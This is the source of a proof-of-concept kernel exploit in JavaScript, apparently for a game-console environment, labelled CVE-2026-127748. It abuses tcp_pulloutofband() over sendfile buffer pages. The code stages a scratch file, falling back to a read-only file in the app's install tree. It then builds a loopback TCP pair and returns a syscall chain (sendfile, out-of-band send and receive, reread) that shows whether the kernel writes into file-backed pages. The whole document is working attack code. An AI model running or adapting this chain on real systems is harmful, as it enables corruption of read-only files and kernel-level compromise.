// CVE-2026-127748 PoC: tcp_pulloutofband() in-place shift over an sf_buf page.
//
// poc_prepare() (runs once, after the stack-capture passes):
//   * creates a scratch file (POSIX shm first, then writable paths, then a
//     read-only file in the app's own tree),
//   * builds a loopback TCP pair on 127.0.0.1:40005.
// poc_run() returns the trigger:
//   sendfile(file -> client, 1000 bytes) ; send(MSG_OOB 1 byte) ;
//   send(100 filler bytes) ; recv(MSG_OOB) ; lseek(0) ; read(file).
// Then PROBE_OUTPUTS shows the before/after pages.
const P45_PORT = 0x9c45;

function p45_str(s) {
  const p = malloc(s.length + 1);
  for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
  write8(p + s.length, 0);
  return p;
}

function p45_fill(p, n, seed) {
  for (let i = 0; i < n; i++) write8(p + i, (i + seed) & 0xff);
}

function poc_prepare() {
  const S = { fd: -1, how: 0, writable: 0, srv: -1, cli: -1, conn: -1, rb: -1, rl: -1, rc: -1, nid: '' };
  const sys = (num, args) => Number(native_syscall(num, args));

  // Resolve the app path before any arena allocations; with_arena can rewind.
  try { S.nid = get_nidpath(); } catch (e) { S.nid = ''; }

  const SIZE = 0x2000;
  const pattern = malloc(SIZE);
  p45_fill(pattern, SIZE, 0x41);
  S.pattern = pattern;
  S.before = malloc(0x1000);
  S.after = malloc(0x1000);
  S.status = malloc(0x80);
  for (let i = 0; i < 0x80; i++) write8(S.status + i, 0);

  const O_RDWR = 2, O_CREAT = 0x200, O_TRUNC = 0x400;

  // 1. POSIX shm (isolated, does not touch app files).
  const shm_name = p45_str('/glbrk45');
  let fd = sys(0x1e2, [shm_name, O_CREAT | O_RDWR, 0x180]);
  if (fd >= 0) {
    S.how = 1; S.writable = 1;
    sys(0x1e0, [fd, SIZE]);          // ftruncate
    sys(4, [fd, pattern, SIZE]);     // write
  } else {
    // 2. Writable candidates (first one that opens wins).
    const paths = [
      '/tmp/glbrk45.bin',
      '/download0/glbrk45.bin',
      '/user/tmp/glbrk45.bin',
      '/data/glbrk45.bin',
      '/app0/tmp/glbrk45.bin',
    ];
    for (const path of paths) {
      const f = sys(5, [p45_str(path), O_CREAT | O_RDWR | O_TRUNC, 0x180]);
      if (f >= 0) {
        fd = f; S.how = 2; S.writable = 1;
        sys(4, [fd, pattern, SIZE]);
        sys(0x1e0, [fd, SIZE]);
        break;
      }
    }
  }

  // 3. Read-only fallback: any regular file under the app's install path.
  if (fd < 0 && S.nid) {
    const suffixes = ['/sce_sys/param.json', '/param.json', '/index.html', '/app.pkg', '/eboot.bin'];
    for (const suffix of suffixes) {
      const f = sys(5, [p45_str(S.nid + suffix), 0, 0]);
      if (f >= 0) { fd = f; S.how = 3; S.writable = 0; break; }
    }
  }
  S.fd = fd;

  if (fd >= 0) {
    sys(0x1de, [fd, 0, 0]);            // lseek
    sys(3, [fd, S.before, 0x1000]);    // snapshot
  }

  // Loopback TCP pair.
  const sa = malloc(16);
  write8(sa + 0, 16);
  write8(sa + 1, 2);                   // AF_INET
  write8(sa + 2, (P45_PORT >> 8) & 0xff);
  write8(sa + 3, P45_PORT & 0xff);
  write32(sa + 4, 0x0100007f);         // 127.0.0.1
  S.sa = sa;

  if (fd >= 0) {
    S.srv = sys(0x61, [2, 1, 0]);
    S.cli = sys(0x61, [2, 1, 0]);
  }
  if (S.srv >= 0) S.rb = sys(0x68, [S.srv, sa, 16]);
  if (S.rb === 0) S.rl = sys(0x6a, [S.srv, 1]);
  if (S.rl === 0 && S.cli >= 0) S.rc = sys(0x62, [S.cli, sa, 16]);
  if (S.rc === 0) S.conn = sys(0x1e, [S.srv, 0, 0]);

  S.oob = malloc(1); write8(S.oob, 0x41);
  S.filler = malloc(0x100); p45_fill(S.filler, 0x100, 0x42);
  S.sbytes = malloc(8); write32(S.sbytes, 0); write32(S.sbytes + 4, 0);
  S.recvb = malloc(0x100);

  const set = (off, v) => write32(S.status + off, v >>> 0);
  set(0x00, S.fd); set(0x04, S.how); set(0x08, S.writable);
  set(0x10, S.srv); set(0x14, S.cli); set(0x18, S.rb); set(0x1c, S.rl);
  set(0x20, S.rc); set(0x24, S.conn);

  globalThis.P45 = S;
}

function poc_run() {
  const S = globalThis.P45 || { fd: -1, conn: -1, cli: -1 };
  const syswrap = native_context.targets.syscall_wrapper;
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const SF_STUB = lkbase + 0x1da50; // sendfile (393) full libkernel stub

  if (S.status) {
    globalThis.PROBE_OUTPUTS = [
      { tag: 'status', addr: S.status, length: 0x40 },
      { tag: 'before', addr: S.before, length: 64 },
      { tag: 'after0', addr: S.after, length: 64 },
      { tag: 'after1', addr: S.after + 0x3c0, length: 64 },
      { tag: 'after2', addr: S.after + 0x3e0, length: 64 },
      { tag: 'after3', addr: S.after + 0x3e8, length: 64 },
      { tag: 'sbytes', addr: S.sbytes, length: 8 },
    ];
  }

  if (!S.status || S.fd < 0 || S.conn < 0 || S.cli < 0) {
    return [{ rax: 0x14, address: syswrap, args: [], tag: 'prereq_fail' }];
  }

  // sendfile's 7th arg (flags) must be 0. The chain builder places it on the
  // stack for the leaf libkernel stub and returns through pop_rdi.
  return [
    { address: SF_STUB, args: [S.fd, S.cli, 0, 1000, 0, S.sbytes], stack_args: [0], tag: 'sendfile' },
    { rax: 0x85, address: syswrap, args: [S.cli, S.oob, 1, 1, 0, 0], tag: 'send_oob' },
    { rax: 0x85, address: syswrap, args: [S.cli, S.filler, 0x100, 0, 0, 0], tag: 'send_fill' },
    { rax: 0x1d, address: syswrap, args: [S.conn, S.recvb, 0x100, 1, 0, 0], tag: 'recv_oob' },
    { rax: 0x1de, address: syswrap, args: [S.fd, 0, 0], tag: 'lseek' },
    { rax: 0x3, address: syswrap, args: [S.fd, S.after, 0x1000], tag: 'read_after' },
  ];
}
